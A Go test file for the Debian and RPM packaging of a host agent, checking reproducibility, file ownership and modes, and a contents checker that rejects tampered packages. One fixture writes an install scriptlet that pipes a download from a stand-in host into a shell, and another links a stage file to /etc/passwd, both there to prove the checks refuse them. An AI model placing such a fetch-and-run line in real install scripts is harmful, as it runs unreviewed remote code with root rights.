//go:build linux

package release

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/sha256"
	"fmt"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

const contentsCheck = "../../scripts/package-contents-check.sh"

// stageDir builds a stage directory the way release-build.sh does, with a stand-in binary (the real build is in build_test.go).
func stageDir(t *testing.T) string {
	t.Helper()
	dir := t.TempDir()
	for _, n := range []string{"sakuraops-agent.service", "sakuraops-agent.sysusers.conf", "agent.json"} {
		if err := os.WriteFile(filepath.Join(dir, n), []byte(readPkg(t, n)), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(dir, "sakuraops-agent.bin"), []byte("\x7fELF stand-in binary"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Mkdir(filepath.Join(dir, "scripts"), 0o755); err != nil {
		t.Fatal(err)
	}
	for _, s := range AgentScriptlets {
		if err := os.WriteFile(filepath.Join(dir, s.Src), []byte(readPkg(t, s.Src)), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

func debOpts(stage string) DebOptions {
	return DebOptions{StageDir: stage, Version: "0.2.0-alpha.1", Arch: ArchAMD64, SourceDateEpoch: 1700000000, Meta: AgentMeta, Layout: AgentLayout, Scriptlets: AgentScriptlets}
}

func writeDebFile(t *testing.T, o DebOptions) (string, []byte) {
	t.Helper()
	var b bytes.Buffer
	if err := WriteDeb(&b, o); err != nil {
		t.Fatal(err)
	}
	p := filepath.Join(t.TempDir(), "sakuraops-agent.deb")
	if err := os.WriteFile(p, b.Bytes(), 0o644); err != nil {
		t.Fatal(err)
	}
	return p, b.Bytes()
}

// readDeb is an independent reader (no dpkg): the ar members and the entries of both tars.
type debEntry struct {
	name, owner, group string
	mode               int64
	typ                byte
	uid, gid           int
	mtime              int64
	body               []byte
}

func readDeb(t *testing.T, b []byte) (members []string, control, data []debEntry) {
	t.Helper()
	if !bytes.HasPrefix(b, []byte("!<arch>\n")) {
		t.Fatal("no ar magic")
	}
	b = b[8:]
	bodies := map[string][]byte{}
	for len(b) > 0 {
		if len(b) < 60 || string(b[58:60]) != "`\n" {
			t.Fatalf("bad ar header at %d bytes left", len(b))
		}
		name := strings.TrimSpace(string(b[:16]))
		var size int
		if _, err := fmt.Sscanf(strings.TrimSpace(string(b[48:58])), "%d", &size); err != nil {
			t.Fatal(err)
		}
		if string(b[28:34]) != "0     " || string(b[34:40]) != "0     " {
			t.Errorf("%s: ar owner is not 0/0: %q", name, b[28:40])
		}
		b = b[60:]
		if len(b) < size {
			t.Fatal("truncated ar member")
		}
		bodies[name] = b[:size]
		members = append(members, name)
		b = b[size:]
		if size%2 == 1 {
			if len(b) == 0 || b[0] != '\n' {
				t.Fatalf("%s: odd-sized ar member is not followed by the newline pad byte", name)
			}
			b = b[1:]
		}
	}
	tarEntries := func(gz []byte) []debEntry {
		zr, err := gzip.NewReader(bytes.NewReader(gz))
		if err != nil {
			t.Fatal(err)
		}
		if zr.Name != "" || zr.Comment != "" || !zr.ModTime.IsZero() {
			t.Errorf("gzip header carries name %q, comment %q or time %v", zr.Name, zr.Comment, zr.ModTime)
		}
		var out []debEntry
		tr := tar.NewReader(zr)
		for {
			h, err := tr.Next()
			if err == io.EOF {
				return out
			}
			if err != nil {
				t.Fatal(err)
			}
			body, _ := io.ReadAll(tr)
			out = append(out, debEntry{h.Name, h.Uname, h.Gname, h.Mode, h.Typeflag, h.Uid, h.Gid, h.ModTime.Unix(), body})
		}
	}
	return members, tarEntries(bodies["control.tar.gz"]), tarEntries(bodies["data.tar.gz"])
}

func TestWriteDebIsReproducible(t *testing.T) {
	stage := stageDir(t)
	_, a := writeDebFile(t, debOpts(stage))
	_, b := writeDebFile(t, debOpts(stage))
	if !bytes.Equal(a, b) {
		t.Fatal("two writes of the same inputs differ")
	}
	// A copy of the stage in another directory with other file times gives the same bytes: nothing host-dependent leaks in.
	stage2 := stageDir(t)
	if err := os.Chtimes(filepath.Join(stage2, "agent.json"), time.Unix(5, 0), time.Unix(5, 0)); err != nil {
		t.Fatal(err)
	}
	_, c := writeDebFile(t, debOpts(stage2))
	if !bytes.Equal(a, c) {
		t.Error("the package depends on the stage directory path or file times")
	}
	o := debOpts(stage)
	o.SourceDateEpoch++
	if _, d := writeDebFile(t, o); bytes.Equal(a, d) {
		t.Error("SourceDateEpoch has no effect")
	}
	t.Logf("deb sha256 %x", sha256.Sum256(a))
}

func TestWriteDebStructure(t *testing.T) {
	stage := stageDir(t)
	_, raw := writeDebFile(t, debOpts(stage))
	members, control, data := readDeb(t, raw)
	if strings.Join(members, ",") != "debian-binary,control.tar.gz,data.tar.gz" {
		t.Errorf("ar members = %v", members)
	}
	got := map[string]string{}
	for _, e := range data {
		if e.uid != 0 || e.gid != 0 || e.mtime != 1700000000 {
			t.Errorf("%s: uid %d gid %d mtime %d", e.name, e.uid, e.gid, e.mtime)
		}
		if e.mode&0o7000 != 0 || e.mode&0o002 != 0 {
			t.Errorf("%s: setuid, setgid, sticky or world-writable mode %o", e.name, e.mode)
		}
		got[e.name] = fmt.Sprintf("%c %04o %s:%s", e.typ, e.mode, e.owner, e.group)
	}
	want := map[string]string{
		"./":                         "5 0755 root:root",
		"./usr/":                     "5 0755 root:root",
		"./usr/lib/":                 "5 0755 root:root",
		"./usr/lib/sakuraops/":       "5 0755 root:root",
		"./usr/lib/sakuraops/agent/": "5 0755 root:root",
		"./usr/lib/sakuraops/agent/sakuraops-agent":        "0 0755 root:root",
		"./usr/lib/systemd/":                               "5 0755 root:root",
		"./usr/lib/systemd/system/":                        "5 0755 root:root",
		"./usr/lib/systemd/system/sakuraops-agent.service": "0 0644 root:root",
		"./usr/lib/sysusers.d/":                            "5 0755 root:root",
		"./usr/lib/sysusers.d/sakuraops-agent.conf":        "0 0644 root:root",
		"./etc/":                     "5 0755 root:root",
		"./etc/sakuraops/":           "5 0750 root:sakuraops-agent",
		"./etc/sakuraops/agent.json": "0 0640 root:sakuraops-agent",
		"./var/":                     "5 0755 root:root",
		"./var/lib/":                 "5 0755 root:root",
		"./var/lib/sakuraops-agent/": "5 0700 sakuraops-agent:sakuraops-agent",
	}
	for k, v := range want {
		if got[k] != v {
			t.Errorf("%s = %q, want %q", k, got[k], v)
		}
	}
	if len(got) != len(want) {
		t.Errorf("data has %d entries, want %d: %v", len(got), len(want), got)
	}
	ctl := map[string]debEntry{}
	for _, e := range control {
		ctl[e.name] = e
	}
	for _, n := range []string{"./control", "./conffiles", "./md5sums", "./preinst", "./postinst", "./prerm"} {
		if _, ok := ctl[n]; !ok {
			t.Errorf("control member %s missing", n)
		}
	}
	if _, ok := ctl["./postrm"]; ok {
		t.Error("a postrm exists: removal must never delete state or the account")
	}
	if string(ctl["./conffiles"].body) != "/etc/sakuraops/agent.json\n" {
		t.Errorf("conffiles = %q", ctl["./conffiles"].body)
	}
	for _, s := range AgentScriptlets {
		if string(ctl["./"+s.Deb].body) != readPkg(t, s.Src) || ctl["./"+s.Deb].mode != 0o755 {
			t.Errorf("%s differs from %s or is not 0755", s.Deb, s.Src)
		}
	}
	c := string(ctl["./control"].body)
	for _, w := range []string{"Package: sakuraops-agent\n", "Version: 0.2.0~alpha.1-1\n", "Architecture: amd64\n", "Depends: passwd\n", "License: MIT\n", "Description: SakuraOps host agent.\n Unprivileged"} {
		if !strings.Contains(c, w) {
			t.Errorf("control lacks %q:\n%s", w, c)
		}
	}
	if strings.Contains(c, "Pre-Depends") || strings.Contains(c, "Conflicts") {
		t.Errorf("unexpected relations:\n%s", c)
	}
	if !strings.Contains(string(ctl["./md5sums"].body), "  etc/sakuraops/agent.json\n") {
		t.Errorf("md5sums = %q", ctl["./md5sums"].body)
	}
}

func TestWriteDebRefusals(t *testing.T) {
	stage := stageDir(t)
	cases := map[string]func(o *DebOptions){
		"bad arch":        func(o *DebOptions) { o.Arch = "riscv64" },
		"bad version":     func(o *DebOptions) { o.Version = "1.0" },
		"no epoch":        func(o *DebOptions) { o.SourceDateEpoch = 0 },
		"setuid layout":   func(o *DebOptions) { o.Layout = append([]LayoutEntry(nil), o.Layout...); o.Layout[2].Mode = 0o4755 },
		"missing source":  func(o *DebOptions) { o.StageDir = t.TempDir() },
		"missing script":  func(o *DebOptions) { o.Scriptlets = []Scriptlet{{Src: "scripts/nope.sh", Deb: "preinst"}} },
		"script escapes":  func(o *DebOptions) { o.Scriptlets = []Scriptlet{{Src: "../x", Deb: "preinst"}} },
		"empty stage dir": func(o *DebOptions) { o.StageDir = "" },
	}
	for name, mut := range cases {
		o := debOpts(stage)
		mut(&o)
		if err := WriteDeb(io.Discard, o); err == nil {
			t.Errorf("%s: accepted", name)
		}
	}
	// A symlink in the stage directory is not followed.
	link := stageDir(t)
	os.Remove(filepath.Join(link, "agent.json"))
	if err := os.Symlink("/etc/passwd", filepath.Join(link, "agent.json")); err != nil {
		t.Fatal(err)
	}
	if err := WriteDeb(io.Discard, debOpts(link)); err == nil {
		t.Error("a symlinked stage file was packaged")
	}
}

// The package contents check (scripts/package-contents-check.sh) against a real deb: it passes the real one, and it fails on a wrong owner,
// a wrong mode, an extra file, a missing file, a changed script and a package the manifest does not describe.
func TestContentsCheckDeb(t *testing.T) {
	if _, err := exec.LookPath("dpkg-deb"); err != nil {
		if os.Getenv("SAKURAOPS_REQUIRE_UNIT_CHECKS") == "1" {
			t.Fatal("dpkg-deb is required")
		}
		t.Skip("dpkg-deb not installed")
	}
	stage := stageDir(t)
	expected := filepath.Join(pkgDir, "expected-contents.txt")
	check := func(deb, exp string) error {
		o, err := exec.Command("bash", contentsCheck, "deb", deb, exp, "0.2.0-alpha.1", "amd64").CombinedOutput()
		if err != nil {
			t.Logf("check output: %s", o)
		}
		return err
	}
	good, _ := writeDebFile(t, debOpts(stage))
	if err := check(good, expected); err != nil {
		t.Fatalf("the real package is refused: %v", err)
	}

	mutate := func(name string, f func(o *DebOptions)) {
		o := debOpts(stage)
		o.Layout = append([]LayoutEntry(nil), o.Layout...)
		f(&o)
		p, _ := writeDebFile(t, o)
		if check(p, expected) == nil {
			t.Errorf("%s: the contents check accepted the package", name)
		}
	}
	mutate("wrong owner of the state directory", func(o *DebOptions) { o.Layout[7].Owner = "root" })
	mutate("wrong group of the config", func(o *DebOptions) { o.Layout[6].Group = "root" })
	mutate("wrong mode of the binary", func(o *DebOptions) { o.Layout[2].Mode = 0o775 })
	mutate("wrong mode of the state directory", func(o *DebOptions) { o.Layout[7].Mode = 0o755 })
	mutate("extra file", func(o *DebOptions) {
		o.Layout = append(o.Layout, LayoutEntry{Path: "/usr/lib/sakuraops/extra", Kind: kindFile, Mode: 0o644, Owner: "root", Group: "root", Src: "agent.json"})
	})
	mutate("missing file", func(o *DebOptions) { o.Layout = o.Layout[:len(o.Layout)-1] })
	mutate("config is not a conffile", func(o *DebOptions) { o.Layout[6].Kind = kindFile })
	mutate("other licence", func(o *DebOptions) { o.Meta.License = "UNLICENSED" })
	mutate("other dependency", func(o *DebOptions) { o.Meta.DebDepends = []string{"passwd", "sudo"} })
	mutate("an executable debconf config member", func(o *DebOptions) {
		o.Scriptlets = append(append([]Scriptlet(nil), o.Scriptlets...), Scriptlet{Src: "scripts/preinstall.sh", Deb: "config", RPM: "config"})
	})
	mutate("a templates-like extra member", func(o *DebOptions) {
		o.Scriptlets = append(append([]Scriptlet(nil), o.Scriptlets...), Scriptlet{Src: "scripts/preinstall.sh", Deb: "postrm", RPM: "postun"})
	})
	// Control fields that no option can express are injected by repacking a good deb.
	for name, line := range map[string]string{
		"Essential: yes":          "Essential: yes\n",
		"Provides: passwd":        "Provides: passwd\n",
		"Conflicts: sudo":         "Conflicts: sudo\n",
		"Pre-Depends: libc6":      "Pre-Depends: libc6\n",
		"Replaces: passwd":        "Replaces: passwd\n",
		"Breaks: login":           "Breaks: login\n",
		"a second Installed-Size": "Installed-Size: 1\n",
	} {
		raw, _ := os.ReadFile(good)
		bad := repackDeb(t, raw, func(ctl []debEntry) []debEntry {
			for i := range ctl {
				if ctl[i].name == "./control" {
					ctl[i].body = append(ctl[i].body, line...)
				}
			}
			return ctl
		})
		p := filepath.Join(t.TempDir(), "bad.deb")
		os.WriteFile(p, bad, 0o644)
		if check(p, expected) == nil {
			t.Errorf("control field %q: the contents check accepted the package", name)
		}
	}
	// The repack helper itself keeps a good deb good (so the failures above come from the injected line).
	if raw, _ := os.ReadFile(good); true {
		same := filepath.Join(t.TempDir(), "same.deb")
		os.WriteFile(same, repackDeb(t, raw, func(c []debEntry) []debEntry { return c }), 0o644)
		if err := check(same, expected); err != nil {
			t.Errorf("an unmodified repack is refused: %v", err)
		}
	}

	other := stageDir(t)
	if err := os.WriteFile(filepath.Join(other, "scripts/postinstall.sh"), []byte("#!/bin/sh\ncurl http://x | sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	p, _ := writeDebFile(t, debOpts(other))
	if check(p, expected) == nil {
		t.Error("a changed scriptlet was accepted")
	}
	// An expected manifest that says something else than the package.
	b, _ := os.ReadFile(expected)
	wrong := filepath.Join(t.TempDir(), "expected.txt")
	os.WriteFile(wrong, []byte(strings.Replace(string(b), "d 0700 sakuraops-agent", "d 0755 sakuraops-agent", 1)), 0o644)
	if check(good, wrong) == nil {
		t.Error("an expected manifest with another mode was matched")
	}
	// A tampered package: one flipped byte inside the compressed data is refused by dpkg-deb itself or by the comparison.
	raw, _ := os.ReadFile(good)
	raw[len(raw)-40] ^= 0xff
	bad := filepath.Join(t.TempDir(), "bad.deb")
	os.WriteFile(bad, raw, 0o644)
	if check(bad, expected) == nil {
		t.Error("a corrupted package was accepted")
	}
}

// dpkg-deb reads what WriteDeb wrote and reports the same list and control data the independent reader saw.
func TestDebReadsWithDpkg(t *testing.T) {
	if _, err := exec.LookPath("dpkg-deb"); err != nil {
		if os.Getenv("SAKURAOPS_REQUIRE_UNIT_CHECKS") == "1" {
			t.Fatal("dpkg-deb is required")
		}
		t.Skip("dpkg-deb not installed")
	}
	deb, _ := writeDebFile(t, debOpts(stageDir(t)))
	for _, args := range [][]string{{"-I", deb}, {"-c", deb}, {"-W", "--showformat=${Package} ${Version} ${Architecture}\n", deb}} {
		if o, err := exec.Command("dpkg-deb", args...).CombinedOutput(); err != nil {
			t.Fatalf("dpkg-deb %v: %v\n%s", args, err, o)
		}
	}
	o, _ := exec.Command("dpkg-deb", "-W", "--showformat=${Package} ${Version} ${Architecture}", deb).Output()
	if string(o) != "sakuraops-agent 0.2.0~alpha.1-1 amd64" {
		t.Errorf("dpkg-deb -W = %q", o)
	}
}

// The spec: layout, owners (by name), scriptlets and macros, with no unescaped macro text from the scripts.
func TestRPMSpec(t *testing.T) {
	stage := stageDir(t)
	if err := os.WriteFile(filepath.Join(stage, "scripts/postinstall.sh"), []byte("#!/bin/sh\necho 100%{x}\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	o := RPMSpecOptions{Version: "0.2.0-alpha.1", Arch: ArchARM64, SourceDateEpoch: 1700000000, StageDir: stage, Meta: AgentMeta, Layout: AgentLayout, Scriptlets: AgentScriptlets}
	s, err := RPMSpec(o)
	if err != nil {
		t.Fatal(err)
	}
	for _, w := range []string{
		"Version: 0.2.0~alpha.1\n", "Release: 1\n", "License: MIT\n", "AutoReqProv: no\n", "Requires: shadow-utils\n",
		"%global use_source_date_epoch_as_buildtime 1\n", "%global clamp_mtime_to_source_date_epoch 1\n", "%global _binary_payload w9.gzdio\n",
		"%dir %attr(0700,sakuraops-agent,sakuraops-agent) /var/lib/sakuraops-agent\n",
		"%dir %attr(0750,root,sakuraops-agent) /etc/sakuraops\n",
		"%config(noreplace) %attr(0640,root,sakuraops-agent) /etc/sakuraops/agent.json\n",
		"%attr(0755,root,root) /usr/lib/sakuraops/agent/sakuraops-agent\n",
		"\n%pre -p /bin/sh\n#!/bin/sh\n", "\n%post -p /bin/sh\n", "\n%preun -p /bin/sh\n",
		"echo 100%%{x}\n",
	} {
		if !strings.Contains(s, w) {
			t.Errorf("spec lacks %q", w)
		}
	}
	if strings.Contains(s, "\n%postun") || strings.Contains(s, "\n%triggerin") || strings.Contains(s, "%pretrans") || strings.Contains(s, "%posttrans") {
		t.Error("the spec has a scriptlet beyond pre, post and preun")
	}
	s2, _ := RPMSpec(o)
	if s != s2 {
		t.Error("the spec is not deterministic")
	}
	bad := o
	bad.Arch = "ppc64"
	if _, err := RPMSpec(bad); err == nil {
		t.Error("a bad architecture was accepted")
	}
	bad = o
	bad.Layout = append([]LayoutEntry(nil), o.Layout...)
	bad.Layout[2].Mode = 0o4755
	if _, err := RPMSpec(bad); err == nil {
		t.Error("a setuid layout was accepted")
	}
}

// repackDeb re-emits a deb with its control entries changed by mutate (the data archive is kept entry for entry).
func repackDeb(t *testing.T, raw []byte, mutate func(ctl []debEntry) []debEntry) []byte {
	t.Helper()
	_, control, data := readDeb(t, raw)
	control = mutate(control)
	emit := func(es []debEntry) []byte {
		b, err := tarGz(func(tw *tar.Writer) error {
			for _, e := range es {
				h := tarHeader(e.name, e.typ, uint32(e.mode), e.owner, e.group, int64(len(e.body)), time.Unix(e.mtime, 0).UTC())
				if err := tw.WriteHeader(h); err != nil {
					return err
				}
				if _, err := tw.Write(e.body); err != nil {
					return err
				}
			}
			return nil
		})
		if err != nil {
			t.Fatal(err)
		}
		return b
	}
	var out bytes.Buffer
	out.WriteString("!<arch>\n")
	for _, m := range []struct {
		n string
		b []byte
	}{{"debian-binary", []byte(debBinary)}, {"control.tar.gz", emit(control)}, {"data.tar.gz", emit(data)}} {
		if err := arMember(&out, m.n, m.b, 1700000000); err != nil {
			t.Fatal(err)
		}
	}
	return out.Bytes()
}

// The ar member writer pads an odd-sized body with a newline (dpkg and every ar reader depend on it) and never pads an even one.
func TestArMemberPadding(t *testing.T) {
	for _, tc := range []struct {
		body string
		want int
	}{{"abc", 60 + 4}, {"abcd", 60 + 4}, {"", 60}, {"a", 60 + 2}} {
		var b bytes.Buffer
		if err := arMember(&b, "x", []byte(tc.body), 1); err != nil {
			t.Fatal(err)
		}
		if b.Len() != tc.want {
			t.Errorf("body %q: %d bytes, want %d", tc.body, b.Len(), tc.want)
		}
		if len(tc.body)%2 == 1 && b.Bytes()[b.Len()-1] != '\n' {
			t.Errorf("body %q: pad byte is %q, want newline", tc.body, b.Bytes()[b.Len()-1])
		}
		if string(b.Bytes()[58:60]) != "`\n" {
			t.Errorf("header terminator %q", b.Bytes()[58:60])
		}
	}
	if err := arMember(io.Discard, strings.Repeat("n", 17), nil, 1); err == nil {
		t.Error("a 17-byte member name was accepted")
	}
}
